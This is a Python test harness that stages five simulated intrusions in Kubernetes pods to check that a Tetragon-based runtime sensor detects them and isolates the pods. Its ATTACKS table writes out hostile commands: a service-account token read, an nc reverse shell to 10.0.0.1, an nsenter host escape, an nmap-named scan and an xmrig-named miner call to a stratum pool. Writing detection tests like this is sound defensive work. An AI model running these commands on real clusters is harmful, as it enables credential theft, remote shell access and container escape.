"""Live check of I (runtime sensor) through the real controller, with Tetragon installed (deploy/tetragon/).

Five pods in kv-rt; each one gets ONE attack through `kubectl exec`, as an intruder with a shell would do it:

  token    cat the service-account token                       -> SensitiveFileRead
  shell    nc ... -e /bin/sh (a reverse shell)                  -> ReverseShell
  escape   nsenter -t 1 -m (into the host's mount namespace)   -> EscapeAttempt
  scan     a port scanner named nmap                            -> AttackTool
  miner    a miner named xmrig with a stratum+tcp pool          -> CryptoMiner

The binaries are busybox copies under the attack tool's name: Tetragon sees the name and the arguments, which is what
the rules use; nothing real is scanned or mined. First a quiet period (no attack) counts false alarms; the shop's own
health checks run all the time. Each alarm must lead to isolate_pod -> approval (the test harness) -> applied ->
verified. Output: runs/runtime_live_<time>/report.json

    python tools/runtime_live.py
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
CTX, NS = "kavach", "kv-rt"
os.environ["MSYS_NO_PATHCONV"] = "1"  # Git Bash on Windows rewrites /var/... arguments otherwise
ATTACKS = {
    "token": ["cat", "/var/run/secrets/kubernetes.io/serviceaccount/token"],
    "shell": ["sh", "-c", "nc 10.0.0.1 4444 -e /bin/sh; true"],
    "escape": ["sh", "-c", "nsenter -t 1 -m -- true; true"],
    "scan": ["sh", "-c", "cp /bin/busybox /tmp/nmap && /tmp/nmap -sS 10.0.0.0/24; true"],
    "miner": ["sh", "-c", "cp /bin/busybox /tmp/xmrig && /tmp/xmrig -o stratum+tcp://pool.example:3333; true"],
}
EXPECT = {"token": "SensitiveFileRead", "shell": "ReverseShell", "escape": "EscapeAttempt", "scan": "AttackTool",
          "miner": "CryptoMiner"}
STAGES = ("incident", "guards", "approval", "execute", "verify_immediate", "verify_eventual", "rollback", "escalate",
          "plan_rejected")


def kubectl(*args, input_text=None, timeout=120):
    return subprocess.run(["kubectl", "--context", CTX, *args], input=input_text, capture_output=True, text=True,
                          timeout=timeout)


def pods_manifest() -> str:
    docs = [f"apiVersion: v1\nkind: Namespace\nmetadata: {{name: {NS}}}"]
    for name in ATTACKS:
        docs.append(f"""apiVersion: apps/v1
kind: Deployment
metadata: {{name: {name}, namespace: {NS}}}
spec:
  replicas: 1
  selector: {{matchLabels: {{app: {name}}}}}
  template:
    metadata: {{labels: {{app: {name}}}}}
    spec:
      containers:
      - name: app
        image: busybox:1.36
        imagePullPolicy: IfNotPresent
        command: ["sh", "-c", "sleep 36000"]""")
    return "\n---\n".join(docs) + "\n"


def main() -> int:
    from kavach.adapters.k8s_sources import KubernetesPodSource
    from kavach.adapters.kubernetes import KubernetesCluster
    from kavach.adapters.memory import MemoryAuditLog, StaticApproval
    from kavach.bootstrap import Settings, build_controller
    from kavach.controller import Sources
    from kavach.detectors.runtime import TetragonSource

    run = ROOT / "runs" / f"runtime_live_{time.strftime('%Y%m%d-%H%M%S')}"
    run.mkdir(parents=True, exist_ok=True)
    kubectl("delete", "namespace", NS, "--wait=true", "--ignore-not-found", timeout=180)
    kubectl("apply", "-f", "-", input_text=pods_manifest())
    kubectl("-n", NS, "wait", "--for=condition=Available", "deploy", "--all", "--timeout=120s")
    audit = MemoryAuditLog()
    approval = StaticApproval(True, who="test harness, in place of the person")
    settings = Settings(mode="enforce", approval_mode="strict", autonomy_ledger="", incident_memory="",
                        detectors=["runtime_sensor"], learned_fixes="", learn_fixes=False, fix_debts="",
                        investigations_per_hour=0, verify_quiet_ticks=2, verify_deadline_ticks=6)
    src = TetragonSource(context=CTX, since="20s")
    c = build_controller(settings, cluster=KubernetesCluster(), audit=audit, approval=approval,
                         sources=Sources(pods=KubernetesPodSource([NS]), runtime=src))
    c.escalation_cooldown_s = 0
    t0, log = time.time(), []

    def tick(phase: str):
        n = len(audit.entries())
        c.tick()
        for e in audit.entries()[n:]:
            if e["stage"] in STAGES:
                row = {"t": round(time.time() - t0), "phase": phase, "stage": e["stage"]}
                for k in ("incident", "subject", "remedy", "reason", "passed", "approved", "category", "diagnosis"):
                    if k in e:
                        row[k] = e[k]
                log.append(row)
                print(json.dumps(row, default=str)[:240], flush=True)
        time.sleep(10)

    print("--- quiet period: 6 ticks, no attack", flush=True)
    for _ in range(6):
        tick("quiet")
    quiet_alarms = sum(1 for r in log if r["stage"] == "incident")
    attacked = {}
    for name, cmd in ATTACKS.items():
        pod = kubectl("-n", NS, "get", "pods", "-l", f"app={name}", "-o", "jsonpath={.items[0].metadata.name}").stdout
        attacked[name] = {"pod": pod, "at": round(time.time() - t0)}
        kubectl("-n", NS, "exec", pod, "--", *cmd, timeout=30)
        print(f"--- attack {name} in {pod}", flush=True)
    for _ in range(14):
        tick("attack")
    result = {}
    for name, a in attacked.items():
        ids = {r.get("incident") for r in log if r["stage"] == "incident" and a["pod"] in str(r.get("subject", ""))}
        rows = [r for r in log if r.get("incident") in ids]
        stages = [r["stage"] for r in rows]
        first = next((r["t"] for r in rows if r["stage"] == "incident"), None)
        result[name] = {"pod": a["pod"], "expected": EXPECT[name], "seen": EXPECT[name] in json.dumps(rows, default=str),
                        "detect_s": (first - a["at"]) if first is not None else None,
                        "remedy": next((r.get("remedy") for r in rows if r.get("remedy")), None),
                        "applied": "execute" in stages, "verified": "verify_eventual" in stages,
                        "rolled_back": "rollback" in stages, "stages": stages}
    policies = kubectl("-n", NS, "get", "networkpolicy", "-o", "name").stdout.split()
    report = {"quiet_false_alarms": quiet_alarms, "attacks": result, "network_policies": policies,
              "approvals_asked": len(approval.asked), "log": log}
    (run / "report.json").write_text(json.dumps(report, indent=1, default=str), encoding="utf-8")
    print(json.dumps({"quiet_false_alarms": quiet_alarms, "attacks": {k: {x: v[x] for x in (
        "expected", "seen", "detect_s", "remedy", "applied", "verified", "rolled_back")} for k, v in result.items()},
        "network_policies": policies}, indent=1))
    print(f"wrote {run / 'report.json'}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
